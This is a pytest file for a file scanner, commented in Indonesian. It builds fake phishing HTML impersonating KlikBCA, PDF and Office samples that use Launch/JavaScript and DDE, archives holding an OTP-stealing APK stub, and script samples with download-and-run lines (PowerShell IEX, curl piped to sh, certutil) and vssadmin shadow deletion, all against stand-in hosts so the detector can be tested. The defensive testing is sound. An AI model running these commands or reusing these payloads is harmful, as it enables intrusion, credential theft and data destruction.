"""
Uji Fase 3 pemindai isi file (docs/RENCANA_PEMINDAI_FILE.md §5.2-5.6):
HTML/SVG, isi aktif PDF, arsip rekursif, Office lanjutan & format lama, skrip.

Semua sampel buatan sendiri yang meniru POLA berbahaya; tidak ada yang bisa
merusak apa pun (skrip tidak dijalankan, "program" hanya penanda teks).

Jalankan: python -m pytest scripts/test_konten_file.py -q
"""
import io
import struct
import sys
import tarfile
import gzip
import zipfile
import zlib
from pathlib import Path
from unittest.mock import Mock

import pytest

ROOT = Path(__file__).resolve().parents[1]
for p in (ROOT, ROOT / "scripts"):
    if str(p) not in sys.path:
        sys.path.insert(0, str(p))

from scripts import file_scanner, fixture_apk as F  # noqa: E402
from test_file_scanner import vt_tiruan, zip_bytes  # noqa: E402


def pindai(tmp_path, nama, data, pesan=""):
    p = tmp_path / nama
    p.write_bytes(data)
    return file_scanner.pindai_file(str(p), pesan, vt=vt_tiruan(), log=lambda *_: None)


def kode(h):
    return {t["kode"]: t["tingkat"] for t in h["temuan"]}


def kode_anak(h):
    return {t["kode"]: t["tingkat"] for t in h["temuan"] if (t.get("detail") or {}).get("dalam")}


# ─── HTML / SVG ──────────────────────────────────────────────────────────

PHISING_BCA = b"""<!DOCTYPE html><html><head><title>KlikBCA - Verifikasi Akun</title></head>
<body><h1>BCA</h1><form action="#"><input name="user_id" placeholder="User ID">
<input type="password" name="pin" placeholder="PIN"><button>Masuk</button></form></body></html>"""


@pytest.mark.parametrize("html,kode_harap,tingkat", [
    (PHISING_BCA, "HTML_PHISHING_MEREK", "CRITICAL"),
    (b"<html><form><input type=password name=p></form><script>fetch('https://api.telegram.org/bot1/sendMessage')</script></html>",
     "HTML_KIRIM_KE_TELEGRAM", "CRITICAL"),
    (b"<html><form action='https://kumpul.invalid/p'><input name='otp'></form></html>",
     "HTML_FORM_KREDENSIAL_KE_LUAR", "HIGH"),
    (b"<html><form><input type='password'></form></html>", "HTML_FORM_KREDENSIAL", "HIGH"),
    (b"<html><script>eval(atob('YWxlcnQoMSk='))</script></html>", "HTML_SKRIP_TERSAMAR", "HIGH"),
    (b"<html><script>var b=new Blob([d]);a.download='faktur.iso';</script></html>", "HTML_SELUNDUP_FILE", "HIGH"),
    (b"<html><head><meta http-equiv='refresh' content='0; url=https://tujuan.invalid/x'></head></html>",
     "HTML_REDIRECT_OTOMATIS", "SUSPICIOUS"),
])
def test_html(tmp_path, html, kode_harap, tingkat):
    h = pindai(tmp_path, "lampiran.html", html)
    assert h["jenis"] == "html"
    assert kode(h)[kode_harap] == tingkat


def test_html_biasa_tanpa_temuan(tmp_path):
    h = pindai(tmp_path, "menu.html", b"<html><body><h1>Menu Warung</h1><p>Nasi goreng 15rb</p></body></html>")
    assert kode(h) == {}


def test_html_redirect_masuk_daftar_link(tmp_path):
    h = pindai(tmp_path, "a.html", b"<html><script>window.location='https://tujuan.invalid/x'</script></html>")
    assert "https://tujuan.invalid/x" in h["url"]


def test_svg_berskrip(tmp_path):
    h = pindai(tmp_path, "gambar.svg", b"<svg xmlns='http://www.w3.org/2000/svg' onload='alert(1)'></svg>")
    assert kode(h)["SVG_BERSKRIP"] == "HIGH"


# ─── PDF isi aktif ──────────────────────────────────────────────────────

def _pdf(isi_objek3: bytes, openaction=True) -> bytes:
    return (b"%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R"
            + (b"/OpenAction 3 0 R" if openaction else b"") + b">>endobj\n"
            b"2 0 obj<</Type/Pages/Kids[]/Count 0>>endobj\n3 0 obj" + isi_objek3 + b"endobj\n"
            b"trailer<</Root 1 0 R/Size 4>>\n%%EOF")


def test_pdf_javascript_otomatis(tmp_path):
    k = kode(pindai(tmp_path, "a.pdf", _pdf(b"<</S/JavaScript/JS(app.alert(1))>>")))
    assert k["PDF_JAVASCRIPT"] == "HIGH" and k["PDF_AKSI_OTOMATIS"] == "HIGH"


def test_pdf_launch_critical(tmp_path):
    assert kode(pindai(tmp_path, "a.pdf", _pdf(b"<</S/Launch/F(cmd.exe)>>")))["PDF_JALANKAN_PROGRAM"] == "CRITICAL"


def test_pdf_nama_di_escape_tetap_terdeteksi(tmp_path):
    # `/J#61vaScript` = `/JavaScript` — trik untuk lolos dari pencarian teks.
    k = kode(pindai(tmp_path, "a.pdf", _pdf(b"<</S/J#61vaScript/J#53(app.alert(1))>>")))
    assert k["PDF_JAVASCRIPT"] == "HIGH"


def test_pdf_javascript_dalam_object_stream(tmp_path):
    import fitz
    d = fitz.open(stream=_pdf(b"<</S/JavaScript/JS(app.alert(1))>>"), filetype="pdf")
    d.new_page()
    data = d.tobytes(use_objstms=1, garbage=3, deflate=True)
    assert b"JavaScript" not in data  # tidak terlihat oleh pencarian byte mentah
    assert kode(pindai(tmp_path, "a.pdf", data))["PDF_JAVASCRIPT"] == "HIGH"


def test_pdf_file_tersisip_dipindai_ulang(tmp_path):
    import fitz
    d = fitz.open()
    d.new_page()
    d.embfile_add("Invoice.apk", F.apk(F.manifest(izin=["android.permission.READ_SMS"]),
                                       dex=b"dex https://api.telegram.org/bot/x"))
    h = pindai(tmp_path, "a.pdf", d.tobytes())
    assert kode(h)["PDF_FILE_TERSISIP"] == "SUSPICIOUS"
    assert kode_anak(h)["APK_PENCURI_OTP"] == "CRITICAL"


def test_pdf_biasa_tanpa_isi_aktif(tmp_path):
    import fitz
    d = fitz.open()
    d.new_page().insert_text((50, 50), "Laporan bulanan")
    assert kode(pindai(tmp_path, "a.pdf", d.tobytes())) == {}


# ─── Arsip rekursif ─────────────────────────────────────────────────────

APK_PENCURI = F.apk(F.manifest(izin=["android.permission.RECEIVE_SMS"]), dex=b"dex https://api.telegram.org/bot/x")


def test_arsip_isi_apk_dibongkar(tmp_path):
    h = pindai(tmp_path, "Undangan.zip", zip_bytes({"Undangan Pernikahan.apk": APK_PENCURI}))
    assert kode(h)["ARSIP_BERBAHAYA"] == "CRITICAL"          # sinyal lama tetap
    anak = [t for t in h["temuan"] if t["kode"] == "APK_PENCURI_OTP"]
    assert anak and "Di dalam arsip, `Undangan Pernikahan.apk`" in anak[0]["penjelasan"]


def test_arsip_isi_html_phishing_dibongkar(tmp_path):
    h = pindai(tmp_path, "berkas.zip", zip_bytes({"login.html": PHISING_BCA}))
    assert kode_anak(h)["HTML_PHISHING_MEREK"] == "CRITICAL"


def test_arsip_bersarang_dua_lapis(tmp_path):
    dalam = zip_bytes({"app.apk": APK_PENCURI})
    h = pindai(tmp_path, "luar.zip", zip_bytes({"dalam.zip": dalam}))
    assert kode_anak(h)["APK_PENCURI_OTP"] == "CRITICAL"


def test_arsip_tiga_lapis_tidak_dibongkar_tapi_dicatat(tmp_path):
    l3 = zip_bytes({"app.apk": APK_PENCURI})
    h = pindai(tmp_path, "l1.zip", zip_bytes({"l2.zip": zip_bytes({"l3.zip": l3})}))
    assert "APK_PENCURI_OTP" not in kode(h)
    assert any("tidak dibongkar lagi" in c for c in h["catatan"])


def test_zip_bernama_docx_tetap_dibuka(tmp_path):
    h = pindai(tmp_path, "Surat.docx", zip_bytes({"app.apk": APK_PENCURI}))
    assert h["jenis"] == "zip" and kode_anak(h)["APK_PENCURI_OTP"] == "CRITICAL"


def test_tar_gz_dibongkar(tmp_path):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        info = tarfile.TarInfo("login.html")
        info.size = len(PHISING_BCA)
        tf.addfile(info, io.BytesIO(PHISING_BCA))
    h = pindai(tmp_path, "arsip.tgz", buf.getvalue())
    assert kode_anak(h)["HTML_PHISHING_MEREK"] == "CRITICAL"


def test_gz_tunggal_dibongkar(tmp_path):
    h = pindai(tmp_path, "login.html.gz", gzip.compress(PHISING_BCA))
    assert kode_anak(h)["HTML_PHISHING_MEREK"] == "CRITICAL"


def test_gz_bom_kompresi_tidak_dibongkar(tmp_path):
    # 25 MB nol -> ±25 KB terkompresi. Nol juga "tar kosong yang sah", jadi
    # dulu lolos sebagai arsip ok tanpa isi.
    h = pindai(tmp_path, "x.gz", gzip.compress(b"\0" * (25 * 1024 * 1024)))
    assert kode(h)["ARSIP_BOM_KOMPRESI"] == "CRITICAL"


def _zipcrypto(nama: str, data: bytes, sandi: bytes) -> bytes:
    """ZIP satu entri, terenkripsi ZipCrypto (PKWARE tradisional), metode STORED."""
    k = [0x12345678, 0x23456789, 0x34567890]
    crc_tab = []  # tabel CRC-32 standar (polinomial 0xEDB88320)
    for i in range(256):
        c = i
        for _ in range(8):
            c = (c >> 1) ^ 0xEDB88320 if c & 1 else c >> 1
        crc_tab.append(c)

    def crc_byte(c, b):
        return (c >> 8) ^ crc_tab[(c ^ b) & 0xFF]

    def perbarui(b):
        k[0] = crc_byte(k[0], b)
        k[1] = ((k[1] + (k[0] & 0xFF)) * 134775813 + 1) & 0xFFFFFFFF
        k[2] = crc_byte(k[2], k[1] >> 24)

    for b in sandi:
        perbarui(b)
    crc = zlib.crc32(data) & 0xFFFFFFFF
    polos = bytes(11) + bytes([crc >> 24]) + data
    sandiian = bytearray()
    for b in polos:
        t = (k[2] | 2) & 0xFFFF
        sandiian.append(b ^ (((t * (t ^ 1)) >> 8) & 0xFF))
        perbarui(b)
    n = nama.encode()
    lokal = struct.pack("<IHHHHHIIIHH", 0x04034B50, 20, 1, 0, 0, 0, crc, len(sandiian), len(data), len(n), 0) + n
    pusat = struct.pack("<IHHHHHHIIIHHHHHII", 0x02014B50, 20, 20, 1, 0, 0, 0, crc, len(sandiian),
                        len(data), len(n), 0, 0, 0, 0, 0, 0) + n
    isi = lokal + bytes(sandiian)
    return isi + pusat + struct.pack("<IHHHHIIH", 0x06054B50, 0, 0, 1, 1, len(pusat), len(isi), 0)


def test_zip_terkunci_dibuka_dengan_sandi_dari_pesan(tmp_path):
    arsip = _zipcrypto("Undangan.apk", APK_PENCURI, b"rahasia123")
    with zipfile.ZipFile(io.BytesIO(arsip)) as z:  # pastikan sampelnya sah
        assert z.read("Undangan.apk", pwd=b"rahasia123") == APK_PENCURI
    h = pindai(tmp_path, "Undangan.zip", arsip, pesan="File undangan ya, password: rahasia123")
    assert kode_anak(h)["APK_PENCURI_OTP"] == "CRITICAL"


def test_zip_terkunci_tanpa_sandi_tetap_dilaporkan(tmp_path):
    h = pindai(tmp_path, "a.zip", _zipcrypto("a.apk", APK_PENCURI, b"rahasia123"), pesan="cek ya")
    assert kode(h)["ARSIP_BERBAHAYA"] == "CRITICAL"    # sinyal "terkunci sandi"
    assert any("terkunci sandi" in c for c in h["catatan"])


# ─── Office ─────────────────────────────────────────────────────────────

def _docx(tambahan: dict) -> bytes:
    isi = {"[Content_Types].xml": b"<Types/>", "word/document.xml": b"<w:document/>"}
    isi.update(tambahan)
    return zip_bytes(isi)


def test_office_template_jarak_jauh(tmp_path):
    rels = (b'<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/'
            b'officeDocument/2006/relationships/attachedTemplate" Target="http://jahat.invalid/t.dotm" '
            b'TargetMode="External"/></Relationships>')
    h = pindai(tmp_path, "Surat.docx", _docx({"word/_rels/settings.xml.rels": rels}))
    assert kode(h)["OFFICE_TEMPLATE_JARAK_JAUH"] == "HIGH"
    assert "http://jahat.invalid/t.dotm" in h["url"]


def test_office_dde(tmp_path):
    doc = b'<w:document><w:instrText> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc"</w:instrText></w:document>'
    assert kode(pindai(tmp_path, "a.docx", _docx({"word/document.xml": doc})))["OFFICE_DDE"] == "HIGH"


def test_office_program_tersisip(tmp_path):
    ole = b"\xd0\xcf\x11\xe0" + "Ole10Native".encode("utf-16-le") + b"\0" * 8 + b"Faktur.exe\0C:\\tmp\\Faktur.exe"
    h = pindai(tmp_path, "a.docx", _docx({"word/embeddings/oleObject1.bin": ole}))
    assert kode(h)["OFFICE_PROGRAM_TERSISIP"] == "CRITICAL"


def test_office_dokumen_tersisip_dipindai_ulang(tmp_path):
    dalam = _docx({"word/document.xml": b"<w:instrText>DDEAUTO cmd</w:instrText>"})
    h = pindai(tmp_path, "a.docx", _docx({"word/embeddings/Microsoft_Word_Document.docx": dalam}))
    assert kode_anak(h)["OFFICE_DDE"] == "HIGH"


OLE_HEADER = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 504


def test_office_lama_makro_otomatis(tmp_path):
    data = OLE_HEADER + "_VBA_PROJECT".encode("utf-16-le") + b"\0" * 64 + b"Sub AutoOpen()"
    h = pindai(tmp_path, "Tagihan.doc", data)
    assert h["jenis"] == "office_lama" and kode(h)["OFFICE_MAKRO_AUTO"] == "CRITICAL"


def test_office_lama_tanpa_makro_bukan_tidak_terbaca(tmp_path):
    h = pindai(tmp_path, "biasa.doc", OLE_HEADER + b"teks dokumen biasa")
    assert kode(h) == {}


# ─── Skrip ──────────────────────────────────────────────────────────────

@pytest.mark.parametrize("nama,isi,kode_harap,tingkat", [
    ("a.ps1", b"IEX (New-Object Net.WebClient).DownloadString('http://x.invalid/p')", "SKRIP_UNDUH_JALANKAN", "CRITICAL"),
    ("a.sh", b"#!/bin/sh\ncurl -s http://x.invalid/i | sh", "SKRIP_UNDUH_JALANKAN", "CRITICAL"),
    ("a.bat", b"vssadmin delete shadows /all /quiet", "SKRIP_PERUSAK", "CRITICAL"),
    ("a.bat", b"powershell -enc " + b"A" * 60, "SKRIP_PERINTAH_TERSAMAR", "HIGH"),
    ("a.cmd", b"certutil -urlcache -f http://x.invalid/a.exe a.exe", "SKRIP_ALAT_SISTEM_DISALAHGUNAKAN", "HIGH"),
    ("a.vbs", b'Set s = CreateObject("WScript.Shell")\ns.Run "cmd /c calc"', "SKRIP_JALANKAN_PERINTAH", "HIGH"),
])
def test_skrip_berbahaya(tmp_path, nama, isi, kode_harap, tingkat):
    k = kode(pindai(tmp_path, nama, isi))
    assert k[kode_harap] == tingkat and k["PROGRAM_DARI_CHAT"] == "SUSPICIOUS"


def test_lnk_argumen_utf16(tmp_path):
    lnk = b"L\0\0\0\x01\x14\x02\0" + b"\0" * 60 + ("powershell -enc " + "A" * 60).encode("utf-16-le")
    assert kode(pindai(tmp_path, "Foto.lnk", lnk))["SKRIP_PERINTAH_TERSAMAR"] == "HIGH"


def test_skrip_biasa_hanya_kebijakan_program(tmp_path):
    assert kode(pindai(tmp_path, "halo.bat", b"@echo off\necho halo")) == {"PROGRAM_DARI_CHAT": "SUSPICIOUS"}


# ─── Pipeline ───────────────────────────────────────────────────────────

from test_status_contract import core, OWNER, MESSAGE_ID  # noqa: E402,F401
from test_file_scanner import _file_karantina  # noqa: E402


def test_pipeline_lampiran_html_phishing_cadangan_bila_hermes_gagal(core, monkeypatch):
    # CRITICAL pun kini diselidiki Hermes; Hermes gagal -> alert cadangan
    # dari pemindai. Yang diuji di sini: isi alert cadangan itu.
    core.run_hermes_agent.return_value["alert"] = ""
    monkeypatch.setattr(file_scanner, "_vt_bawaan", lambda: vt_tiruan(
        hash_result={"status": "SKIPPED", "checked": False, "error": "uji"}))
    p = _file_karantina(core, "1_ab_KlikBCA.html", PHISING_BCA)
    core.process_threat_pipeline(OWNER, "whatsapp", p, [], "X", "", MESSAGE_ID)
    core.run_hermes_agent.assert_called_once()
    teks = core.send_alert_to_user.call_args.args[2]
    assert "BAHAYA" in teks and "BCA" in teks


if __name__ == "__main__":
    raise SystemExit(pytest.main([__file__, "-q"]))
